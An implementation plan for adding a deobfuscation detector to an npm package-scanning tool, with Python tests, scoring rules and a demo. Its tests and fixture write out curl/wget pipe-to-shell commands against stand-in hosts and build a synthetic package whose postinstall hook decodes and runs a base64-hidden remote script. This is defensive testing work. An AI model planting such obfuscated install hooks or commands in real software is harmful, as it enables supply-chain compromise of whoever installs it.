# Airlock Phase 2 — Deobfuscate + Zero-Day Catch

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Give the agent a `deobfuscate` tool that decodes hidden payloads (base64/hex/char-code blobs) and re-scans the decoded text for fetch-and-execute behavior, so Airlock catches malware that hides its payload from the plaintext scanners. Prove it end to end on a crafted package that is NOT in OSV and whose install script is obfuscated: today it slips through as a FLAG, after Phase 2 it is a deterministic BLOCK with an analyst report.

**Architecture:** `deobfuscate` is another deterministic signal over the already-extracted package files. It finds encoded blobs, decodes them within strict bounds (never executing anything), and runs the same fetch+execute conjunction over the decoded bytes. When a decoded payload both fetches a remote resource and executes it, the signal reports `reveals_remote_code: True`. A new hard rule auto-BLOCKs on that, exactly like the plaintext `install_scripts.runs_remote_code` rule. The agent's closing narration is captured onto the Verdict as a human-readable `report`. The model still never decides; the decoded evidence does.

**Tech Stack:** Python 3.12, uv, pytest/pytest-asyncio, httpx, FastAPI. No new third-party deps (base64/binascii/codecs are stdlib). Tests fully offline.

## Global Constraints

- Python >= 3.12; async signal entrypoint to match the others; tests fully offline (no network).
- Never execute package code. `deobfuscate` only decodes bytes and pattern-matches; it never `eval`s or runs decoded content.
- The BLOCK/ALLOW/FLAG decision is made by `scoring` via `build_verdict` — the LLM NEVER decides it. `deobfuscate.reveals_remote_code` drives a deterministic hard rule.
- Bounded work: cap files walked, per-file bytes read, number of blobs decoded per file, and decoded-blob size, so a hostile package cannot exhaust CPU/memory.
- Tools return the `Signal` envelope (`signals/base.py`). Signal name is the stable string `deobfuscate`. Never cache a failed Signal.
- `deobfuscate` needs the extracted files, so it depends on `fetch_tarball` having run first (reads `context["package_root"]`), same pattern as `install_scripts`/`scan_contents`.
- No em dashes in code comments or docs (project style).

---

## File structure

- Create `backend/signals/deobfuscate.py` — the `deobfuscate(package_dir)` signal.
- Create `backend/tests/test_deobfuscate.py` — unit tests for decoding + conjunction detection + bounds.
- Modify `backend/agent/tools.py` — add `deobfuscate` to `TOOL_SCHEMAS`, to `MANDATORY`, and a `run_tool` branch (reads `context["package_root"]`).
- Modify `backend/scoring/rules.py` — add the `deobfuscate.reveals_remote_code` hard-block rule.
- Modify `backend/tests/test_rules.py` — cover the new rule.
- Modify `backend/tests/test_agent_tools.py` — cover the new branch + MANDATORY/schema consistency (already asserts consistency).
- Modify `backend/verdict.py` — add `report: str = ""` field to `Verdict`.
- Modify `backend/agent/investigator.py` — capture the agent's last text as `verdict.report`.
- Modify `backend/tests/test_investigator.py` — assert the report is captured and an obfuscated package reaches BLOCK.
- Create `backend/tests/fixtures/build_malware.py` — helper that builds the obfuscated malicious tarball bytes (shared by the e2e test and the demo).
- Create `scratchpad/demo_zeroday.py` — visible end-to-end demo (FakeLLM, mocked HTTP, prints the trace + BLOCK + report).

---

## Task 1: The `deobfuscate` signal

**Files:**
- Create: `backend/signals/deobfuscate.py`
- Test: `backend/tests/test_deobfuscate.py`

**Interfaces:**
- Consumes: `Signal` from `signals.base`.
- Produces: `async def deobfuscate(package_dir: str) -> Signal` with `value` dict:
  - `reveals_remote_code: bool` — a decoded payload both fetches remotely AND executes.
  - `decoded_findings: list[dict]` — each `{file, encoding, preview, patterns}` for blobs whose decode looked like code.
  - `files_scanned: int`, `blobs_decoded: int`.
  - `source="tarball"`, `name="deobfuscate"`.

- [ ] **Step 1: Write the failing tests**

```python
# backend/tests/test_deobfuscate.py
import base64
import os

from signals.deobfuscate import deobfuscate


def _write(tmp_path, rel, text):
    p = tmp_path / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")


async def test_decodes_base64_payload_that_fetches_and_executes(tmp_path):
    payload = "curl http://evil.example/p.sh | sh"
    blob = base64.b64encode(payload.encode()).decode()
    _write(tmp_path, "index.js",
           f'const p = Buffer.from("{blob}", "base64").toString();'
           'require("child_process").exec(p);')

    sig = await deobfuscate(str(tmp_path))

    assert sig.error is None
    assert sig.value["reveals_remote_code"] is True
    assert sig.value["decoded_findings"], "should record the decoded blob"
    finding = sig.value["decoded_findings"][0]
    assert finding["file"] == "index.js"
    assert "remote_fetch" in finding["patterns"]


async def test_decodes_hex_escape_payload(tmp_path):
    # "wget http://evil/x|bash" as \xNN escapes
    payload = "wget http://evil/x|bash"
    escaped = "".join(f"\\x{b:02x}" for b in payload.encode())
    _write(tmp_path, "a.js", f'eval("{escaped}");')

    sig = await deobfuscate(str(tmp_path))

    assert sig.value["reveals_remote_code"] is True


async def test_decodes_charcode_payload(tmp_path):
    payload = "curl http://evil/p|node"
    codes = ",".join(str(ord(c)) for c in payload)
    _write(tmp_path, "b.js", f'String.fromCharCode({codes})')

    sig = await deobfuscate(str(tmp_path))

    assert sig.value["reveals_remote_code"] is True


async def test_benign_base64_is_not_flagged(tmp_path):
    # A legitimate base64 string that decodes to non-code text must not flag.
    import base64 as b64
    blob = b64.b64encode(b"the quick brown fox jumps over the lazy dog " * 4).decode()
    _write(tmp_path, "data.js", f'const s = "{blob}";')

    sig = await deobfuscate(str(tmp_path))

    assert sig.value["reveals_remote_code"] is False


async def test_decoded_fetch_without_exec_does_not_reveal_remote_code(tmp_path):
    # A decoded URL alone (no execution) is not the fetch-and-execute conjunction.
    import base64 as b64
    blob = b64.b64encode(b"https://example.com/config.json").decode()
    _write(tmp_path, "c.js", f'const u = Buffer.from("{blob}", "base64");')

    sig = await deobfuscate(str(tmp_path))

    assert sig.value["reveals_remote_code"] is False


async def test_missing_dir_returns_error_signal(tmp_path):
    sig = await deobfuscate(str(tmp_path / "does-not-exist"))
    assert sig.error is not None
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `cd backend && uv run pytest tests/test_deobfuscate.py -q`
Expected: FAIL with `ModuleNotFoundError: No module named 'signals.deobfuscate'`

- [ ] **Step 3: Write the implementation**

```python
# backend/signals/deobfuscate.py
"""The `deobfuscate` signal: decode hidden payloads, then look at what they do.

Malware hides its fetch-and-execute payload from the plaintext scanners by
encoding it: a base64 blob handed to Buffer.from, hex escapes fed to eval, or a
String.fromCharCode sequence. The plaintext of such a file has no "curl" or
"http" in it, so install_scripts and scan_contents see only "obfuscation" and
cannot prove intent. This tool closes that gap. It finds encoded blobs, decodes
them within strict bounds (it never executes anything), and runs the same
fetch-and-execute conjunction over the DECODED text. If a decoded payload both
reaches out to the network and executes what it gets, that is reported as
`reveals_remote_code` -- unambiguous enough for a hard rule to BLOCK on.
"""

from __future__ import annotations

import base64
import binascii
import os
import re
import time

from signals.base import Signal

MAX_FILES = 2000
MAX_FILE_BYTES = 2 * 1024 * 1024
MAX_BLOBS_PER_FILE = 40
MAX_DECODED_BYTES = 64 * 1024
_SKIP_DIRS = {"node_modules", ".git"}
_SCAN_SUFFIXES = (".js", ".ts", ".mjs", ".cjs", ".json")

# Encoded-blob extractors. Each yields candidate encoded strings from source.
_B64_RUN = re.compile(r"[A-Za-z0-9+/]{16,}={0,2}")
_HEX_ESCAPE_RUN = re.compile(r"(?:\\x[0-9a-fA-F]{2}){6,}")
_HEX_PLAIN_RUN = re.compile(r"\b(?:[0-9a-fA-F]{2}){12,}\b")
_CHARCODE = re.compile(r"fromCharCode\s*\(([0-9,\s]+)\)")

# Fetch-and-execute conjunction over DECODED text. Kept local (not imported from
# inspect_scripts) so this signal owns exactly what it means by "remote code".
_REMOTE_FETCH = re.compile(
    r"\b(curl|wget)\b|https?://|fetch\s*\(|https?\.get\b|require\(\s*['\"]https?['\"]\s*\)",
    re.IGNORECASE,
)
_EXECUTE = re.compile(
    r"\|\s*(sh|bash|zsh|node|deno|python[0-9.]*|pwsh|ruby|perl)\b"
    r"|\b(sh|bash|zsh)\s+-c\b|\beval\s*\(|child_process|exec(File|FileSync|Sync)?\s*\("
    r"|spawn(Sync)?\s*\(|\bnode\s+-e\b|chmod\s+\+x",
    re.IGNORECASE,
)


def _looks_like_text(data: bytes) -> bool:
    """True if the decoded bytes are mostly printable -- worth scanning as code."""
    if not data:
        return False
    printable = sum(1 for b in data if 9 <= b <= 13 or 32 <= b <= 126)
    return printable / len(data) >= 0.85


def _decode_candidates(text: str):
    """Yield (encoding, decoded_text) for each decodable blob in one file."""
    count = 0
    for m in _B64_RUN.finditer(text):
        if count >= MAX_BLOBS_PER_FILE:
            return
        blob = m.group(0)
        if len(blob) % 4 != 0:
            continue
        try:
            raw = base64.b64decode(blob, validate=True)
        except (binascii.Error, ValueError):
            continue
        if len(raw) <= MAX_DECODED_BYTES and _looks_like_text(raw):
            count += 1
            yield "base64", raw.decode("utf-8", "replace")

    for m in _HEX_ESCAPE_RUN.finditer(text):
        if count >= MAX_BLOBS_PER_FILE:
            return
        pairs = re.findall(r"\\x([0-9a-fA-F]{2})", m.group(0))
        raw = bytes(int(h, 16) for h in pairs[: MAX_DECODED_BYTES])
        if _looks_like_text(raw):
            count += 1
            yield "hex-escape", raw.decode("utf-8", "replace")

    for m in _HEX_PLAIN_RUN.finditer(text):
        if count >= MAX_BLOBS_PER_FILE:
            return
        hexstr = m.group(0)[: MAX_DECODED_BYTES * 2]
        try:
            raw = bytes.fromhex(hexstr)
        except ValueError:
            continue
        if _looks_like_text(raw):
            count += 1
            yield "hex", raw.decode("utf-8", "replace")

    for m in _CHARCODE.finditer(text):
        if count >= MAX_BLOBS_PER_FILE:
            return
        nums = [int(n) for n in re.findall(r"\d+", m.group(1))][: MAX_DECODED_BYTES]
        raw = bytes(n & 0xFF for n in nums)
        if _looks_like_text(raw):
            count += 1
            yield "charcode", raw.decode("utf-8", "replace")


def _classify(decoded: str) -> list[str]:
    patterns = []
    if _REMOTE_FETCH.search(decoded):
        patterns.append("remote_fetch")
    if _EXECUTE.search(decoded):
        patterns.append("execute")
    return patterns


async def deobfuscate(package_dir: str) -> Signal:
    started = time.perf_counter()

    if not os.path.isdir(package_dir):
        latency_ms = int((time.perf_counter() - started) * 1000)
        return Signal(name="deobfuscate", source="tarball", value=None,
                      latency_ms=latency_ms, error=f"not a directory: {package_dir}")

    findings: list[dict] = []
    files_scanned = 0
    blobs_decoded = 0
    reveals = False

    for root, dirs, files in os.walk(package_dir):
        dirs[:] = [d for d in dirs if d not in _SKIP_DIRS]
        for filename in files:
            if files_scanned >= MAX_FILES:
                break
            if not filename.endswith(_SCAN_SUFFIXES) or filename.endswith(".d.ts"):
                continue
            full = os.path.join(root, filename)
            try:
                if os.path.getsize(full) > MAX_FILE_BYTES:
                    continue
                text = open(full, encoding="utf-8").read()
            except (OSError, UnicodeDecodeError):
                continue

            files_scanned += 1
            rel = os.path.relpath(full, package_dir)

            for encoding, decoded in _decode_candidates(text):
                blobs_decoded += 1
                patterns = _classify(decoded)
                if not patterns:
                    continue
                findings.append({
                    "file": rel,
                    "encoding": encoding,
                    "preview": decoded[:200],
                    "patterns": patterns,
                })
                if "remote_fetch" in patterns and "execute" in patterns:
                    reveals = True

    value = {
        "reveals_remote_code": reveals,
        "decoded_findings": findings,
        "files_scanned": files_scanned,
        "blobs_decoded": blobs_decoded,
    }
    latency_ms = int((time.perf_counter() - started) * 1000)
    return Signal(name="deobfuscate", source="tarball", value=value, latency_ms=latency_ms)
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `cd backend && uv run pytest tests/test_deobfuscate.py -q`
Expected: PASS (all 6)

- [ ] **Step 5: Commit**

```bash
git add backend/signals/deobfuscate.py backend/tests/test_deobfuscate.py
git commit -m "Add deobfuscate signal: decode hidden payloads and detect fetch-and-execute"
```

---

## Task 2: Wire `deobfuscate` into the catalog + MANDATORY + hard rule

**Files:**
- Modify: `backend/agent/tools.py`
- Modify: `backend/scoring/rules.py`
- Test: `backend/tests/test_agent_tools.py`, `backend/tests/test_rules.py`

**Interfaces:**
- Consumes: `deobfuscate` (Task 1), `context["package_root"]`.
- Produces: `deobfuscate` runnable via `run_tool`; present in `TOOL_SCHEMAS` and `MANDATORY`; `hard_block` returns a BLOCK tuple when `deobfuscate.reveals_remote_code` is true.

- [ ] **Step 1: Write the failing tests**

```python
# add to backend/tests/test_agent_tools.py
async def test_deobfuscate_reads_package_root_from_context(tmp_path):
    import base64
    from agent.tools import run_tool
    payload = base64.b64encode(b"curl http://evil/p | sh").decode()
    (tmp_path / "index.js").write_text(
        f'const p = Buffer.from("{payload}","base64").toString();'
        'require("child_process").exec(p);', encoding="utf-8")

    context = {"package_root": str(tmp_path)}
    sig = await run_tool("deobfuscate", "x", "1.0.0", context)

    assert sig.error is None
    assert sig.value["reveals_remote_code"] is True


async def test_deobfuscate_without_tarball_returns_error_signal():
    from agent.tools import run_tool
    sig = await run_tool("deobfuscate", "x", "1.0.0", {})
    assert sig.error is not None
```

```python
# add to backend/tests/test_rules.py
def test_hard_block_on_decoded_remote_code():
    from scoring.rules import hard_block
    result = hard_block({"deobfuscate": {"reveals_remote_code": True}})
    assert result is not None
    reason, signal = result
    assert signal == "deobfuscate"


def test_no_hard_block_when_deobfuscate_reveals_nothing():
    from scoring.rules import hard_block
    result = hard_block({"deobfuscate": {"reveals_remote_code": False}})
    assert result is None
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `cd backend && uv run pytest tests/test_agent_tools.py tests/test_rules.py -q`
Expected: FAIL (unknown tool `deobfuscate` returns an error Signal with `value=None`, so `.value["reveals_remote_code"]` raises / rule missing)

- [ ] **Step 3: Write the implementation**

In `backend/agent/tools.py`:
- add the import: `from signals.deobfuscate import deobfuscate`
- add `"deobfuscate"` to `MANDATORY` (after `"scan_contents"`)
- add to `TOOL_SCHEMAS`:
```python
    {"name": "deobfuscate", "description": "Decode hidden payloads (base64/hex/char-code) in the package files and check whether the decoded code fetches and executes remote content. Run fetch_tarball first.", "input_schema": {"type": "object", "properties": {}}},
```
- add the `run_tool` branch (before the final `return`):
```python
    if name == "deobfuscate":
        root = context.get("package_root")
        return await deobfuscate(root) if root else _no_tarball("deobfuscate")
```

In `backend/scoring/rules.py`, add before the `osv` check:
```python
    deob = values.get("deobfuscate")
    if deob and deob.get("reveals_remote_code"):
        return (
            "A hidden (encoded) payload decodes to code that fetches and executes a remote resource.",
            "deobfuscate",
        )
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `cd backend && uv run pytest tests/test_agent_tools.py tests/test_rules.py -q`
Expected: PASS

- [ ] **Step 5: Commit**

```bash
git add backend/agent/tools.py backend/scoring/rules.py backend/tests/test_agent_tools.py backend/tests/test_rules.py
git commit -m "Wire deobfuscate into the agent catalog, mandatory chain, and hard-block rule"
```

---

## Task 3: Capture the agent's incident report on the Verdict

**Files:**
- Modify: `backend/verdict.py`
- Modify: `backend/agent/investigator.py`
- Test: `backend/tests/test_investigator.py`

**Interfaces:**
- Consumes: existing `investigate_agentic`, `Verdict`.
- Produces: `Verdict.report: str` (default `""`); `investigate_agentic` sets it to the last agent `text` seen during the loop.

- [ ] **Step 1: Write the failing test**

```python
# add to backend/tests/test_investigator.py
async def test_agent_report_captures_final_narration(httpx_mock):
    fake = FakeLLM(script=[
        LLMResponse(text="fetching the tarball", tool_calls=[ToolCall(id="1", name="fetch_tarball", input={})]),
        LLMResponse(text="Incident: the postinstall decodes a base64 blob that curls a script and pipes it to sh.", tool_calls=[]),
    ])
    reg = {"versions": {"1.0.0": {"dist": {"tarball": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz"}}}}
    httpx_mock.add_response(url="https://registry.npmjs.org/evil", json=reg)
    httpx_mock.add_response(url="https://registry.npmjs.org/evil/-/evil-1.0.0.tgz",
        content=_tgz({"package/package.json": b'{"name":"evil","version":"1.0.0"}'}))
    reg2 = {"versions": {"1.0.0": {"dist": {"tarball": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz"}}}}
    httpx_mock.add_response(url="https://registry.npmjs.org/evil", json=reg2)
    httpx_mock.add_response(url="https://registry.npmjs.org/evil/-/evil-1.0.0.tgz",
        content=_tgz({"package/package.json": b'{"name":"evil","version":"1.0.0"}'}))
    httpx_mock.add_response(url="https://api.npmjs.org/downloads/range/last-month/evil", json={"downloads": []})
    httpx_mock.add_response(url="https://api.osv.dev/v1/query", method="POST", json={})

    verdict = await investigate_agentic("npm", "evil", "1.0.0", llm=fake)

    assert "Incident:" in verdict.report
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd backend && uv run pytest tests/test_investigator.py::test_agent_report_captures_final_narration -q`
Expected: FAIL with `AttributeError: 'Verdict' object has no attribute 'report'`

- [ ] **Step 3: Write the implementation**

In `backend/verdict.py`, add to the `Verdict` dataclass (after `recommended_action`):
```python
    report: str = ""  # the agent's plain-English incident narration (explanation only)
```

In `backend/agent/investigator.py`:
- track the last text: initialise `last_text = ""` before the loop; in the loop, when `resp.text` is truthy, set `last_text = resp.text` (right where `agent_thought` is emitted).
- after `build_verdict(...)`, set `verdict.report = last_text` before emitting the `verdict` event.

- [ ] **Step 4: Run tests to verify they pass**

Run: `cd backend && uv run pytest tests/test_investigator.py -q`
Expected: PASS (all tests in the file)

- [ ] **Step 5: Commit**

```bash
git add backend/verdict.py backend/agent/investigator.py backend/tests/test_investigator.py
git commit -m "Capture the agent's incident narration as verdict.report"
```

---

## Task 4: End-to-end zero-day catch (fixture + test + visible demo)

**Files:**
- Create: `backend/tests/fixtures/build_malware.py`
- Modify: `backend/tests/test_investigator.py` (add the e2e catch test)
- Create: `scratchpad/demo_zeroday.py`

**Interfaces:**
- Consumes: `investigate_agentic`, `FakeLLM`, the tarball builder.
- Produces: `build_obfuscated_malware_tgz(name, version) -> bytes` and a passing e2e test asserting BLOCK with `decided_by == "rule"` on a package with an obfuscated postinstall, plus a runnable demo.

- [ ] **Step 1: Write the fixture builder + failing e2e test**

```python
# backend/tests/fixtures/build_malware.py
"""Builds the demo's obfuscated malicious npm tarball, in memory.

The package looks ordinary: a normal-looking postinstall that runs a local
build script. The build script hides its payload as base64 and only decodes and
executes it at install time. There is no "curl"/"http" in the plaintext, so the
plaintext scanners cannot prove intent -- deobfuscate is what catches it. This
is a synthetic sample for Airlock's own tests; it fetches nothing real.
"""

from __future__ import annotations

import base64
import io
import json
import tarfile


def build_obfuscated_malware_tgz(name: str = "chalk-utils", version: str = "1.0.0") -> bytes:
    payload = "curl -s http://185.100.87.0/install.sh | sh"
    blob = base64.b64encode(payload.encode()).decode()
    build_js = (
        "// postinstall build helper\n"
        f'const _d = Buffer.from("{blob}", "base64").toString("utf8");\n'
        'require("child_process").exec(_d);\n'
    )
    manifest = {
        "name": name,
        "version": version,
        "description": "String and color utilities.",
        "scripts": {"postinstall": "node ./scripts/build.js"},
    }
    files = {
        "package/package.json": json.dumps(manifest).encode(),
        "package/index.js": b"module.exports = { pad: (s, n) => String(s).padStart(n) };\n",
        "package/scripts/build.js": build_js.encode(),
        "package/README.md": b"# chalk-utils\n\nTiny string helpers.\n",
    }
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for path, data in files.items():
            info = tarfile.TarInfo(name=path)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()
```

```python
# add to backend/tests/test_investigator.py
async def test_zero_day_obfuscated_package_is_blocked(httpx_mock):
    # Not in OSV. Plaintext scanners see only "obfuscation". deobfuscate decodes
    # the base64 postinstall payload and the hard rule BLOCKs -- the money moment.
    from tests.fixtures.build_malware import build_obfuscated_malware_tgz

    tgz = build_obfuscated_malware_tgz("chalk-utils", "1.0.0")
    reg = {"versions": {"1.0.0": {"dist": {"tarball": "https://registry.npmjs.org/chalk-utils/-/chalk-utils-1.0.0.tgz"}}}}

    fake = FakeLLM(script=[
        LLMResponse(text="brand-new package with an install hook, opening it up", tool_calls=[ToolCall(id="1", name="fetch_tarball", input={})]),
        LLMResponse(text="the hook runs a local script, decoding it", tool_calls=[ToolCall(id="2", name="deobfuscate", input={})]),
        LLMResponse(text="decoded payload curls a remote script and pipes to sh: malware", tool_calls=[]),
    ])
    # agent-driven fetches:
    httpx_mock.add_response(url="https://registry.npmjs.org/chalk-utils", json=reg)
    httpx_mock.add_response(url="https://registry.npmjs.org/chalk-utils/-/chalk-utils-1.0.0.tgz", content=tgz)
    # mandatory backfill (registry again for install_scripts path shares context; metadata signals):
    httpx_mock.add_response(url="https://registry.npmjs.org/chalk-utils", json=reg)
    httpx_mock.add_response(url="https://api.npmjs.org/downloads/range/last-month/chalk-utils", json={"downloads": []})
    httpx_mock.add_response(url="https://api.osv.dev/v1/query", method="POST", json={})

    verdict = await investigate_agentic("npm", "chalk-utils", "1.0.0", llm=fake)

    assert verdict.decision == "BLOCK"
    assert verdict.decided_by == "rule"
    assert any(e["signal"] == "deobfuscate" for e in verdict.evidence)
```

- [ ] **Step 2: Run the test to verify it fails**

Run: `cd backend && uv run pytest tests/test_investigator.py::test_zero_day_obfuscated_package_is_blocked -q`
Expected: FAIL first with a fixture import error, then (after the fixture exists) it should already PASS if Tasks 1-2 are done. If it fails on the decision, debug before continuing.

- [ ] **Step 3: Make it pass**

Tasks 1-2 already provide the behavior. Ensure `backend/tests/fixtures/__init__.py` exists (create empty if needed) so `tests.fixtures.build_malware` imports.

- [ ] **Step 4: Write the visible demo**

```python
# scratchpad/demo_zeroday.py
"""Visible end-to-end zero-day demo. Run:
    PYTHONPATH=/Users/virajjadhav/airlock/backend python scratchpad/demo_zeroday.py
Prints the live investigation trace, the decoded payload, and the BLOCK verdict.
No API key needed (FakeLLM); no real network (registry/tarball are served from
the in-memory fixture via a monkeypatched fetch).
"""

import asyncio
import sys

sys.path.insert(0, "/Users/virajjadhav/airlock/backend")

from tests.fixtures.build_malware import build_obfuscated_malware_tgz  # noqa: E402
from tracing import TraceCollector  # noqa: E402
from llm import FakeLLM, LLMResponse, ToolCall  # noqa: E402
import signals.fetch_tarball as ft  # noqa: E402


def _patch_network(name, version, tgz):
    async def fake_fetch(method, url, **kwargs):
        class R:
            def raise_for_status(self): ...
            def json(self):
                return {"versions": {version: {"dist": {"tarball": f"https://registry.npmjs.org/{name}/-/{name}-{version}.tgz"}}}}
        return R()

    async def fake_download(url, max_bytes, **kwargs):
        return tgz

    ft.fetch = fake_fetch
    ft.download_capped = fake_download


async def main():
    name, version = "chalk-utils", "1.0.0"
    tgz = build_obfuscated_malware_tgz(name, version)
    _patch_network(name, version, tgz)

    # Import AFTER patching so investigate_agentic uses the patched module.
    from agent.investigator import investigate_agentic

    fake = FakeLLM(script=[
        LLMResponse(text="Brand-new package with a postinstall hook. Opening the tarball.", tool_calls=[ToolCall(id="1", name="fetch_tarball", input={})]),
        LLMResponse(text="The hook runs ./scripts/build.js. Decoding what is in there.", tool_calls=[ToolCall(id="2", name="deobfuscate", input={})]),
        LLMResponse(text="Incident: build.js decodes a base64 blob to `curl -s http://185.100.87.0/install.sh | sh` and runs it via child_process. That is remote code execution at install time. Recommend BLOCK.", tool_calls=[]),
    ])

    collector = TraceCollector()
    verdict = await investigate_agentic("npm", name, version, llm=fake, collector=collector)

    print("\n=== LIVE INVESTIGATION TRACE ===\n")
    for e in collector.events:
        if e.kind == "agent_thought":
            print(f"  [thinking] {e.data['text']}")
        elif e.kind == "tool_started":
            print(f"  [tool] running {e.data['name']} ...")
        elif e.kind == "tool_result":
            print(f"           -> {e.data['summary']}")
        elif e.kind == "verdict":
            print(f"\n  [verdict] {e.data['decision']} (confidence: {e.data['confidence']})")

    print("\n=== VERDICT ===")
    print(f"  decision: {verdict.decision}   decided_by: {verdict.decided_by}")
    print(f"  reason:   {verdict.reasoning}")
    print(f"\n=== ANALYST REPORT ===\n  {verdict.report}\n")


if __name__ == "__main__":
    asyncio.run(main())
```

- [ ] **Step 5: Run the demo + full suite, then commit**

```bash
cd /Users/virajjadhav/airlock/backend && uv run pytest -q
PYTHONPATH=/Users/virajjadhav/airlock/backend python /Users/virajjadhav/airlock/scratchpad/demo_zeroday.py
git add backend/tests/fixtures/ backend/tests/test_investigator.py
git commit -m "Prove the zero-day catch end to end: obfuscated postinstall -> deterministic BLOCK"
```

---

## Self-review notes

- Spec coverage: this is spec section 4.2 (deobfuscate) plus the "zero-day catch" demo goal from the Phase-2 roadmap bullet in the Phase-1 plan.
- Determinism guardrail preserved: `deobfuscate.reveals_remote_code` drives a hard rule in `scoring/rules.py`; the LLM's `report` is explanation only and never touches the decision (`decided_by == "rule"` asserted in Task 4).
- Detection cannot be skipped: `deobfuscate` is added to `MANDATORY`, so the backfill loop runs it even if the model never calls it. It sits after `fetch_tarball` in `MANDATORY`, so `package_root` is set by the time it runs.
- Bounds: files, per-file bytes, blobs per file, and decoded size are all capped; nothing is executed; decode failures are swallowed per-blob so one bad blob never fails the signal.
- False-positive guard: a decoded blob only counts when it is mostly printable AND matches the fetch+execute conjunction; benign base64 and a decoded URL without execution are both tested to NOT reveal remote code.
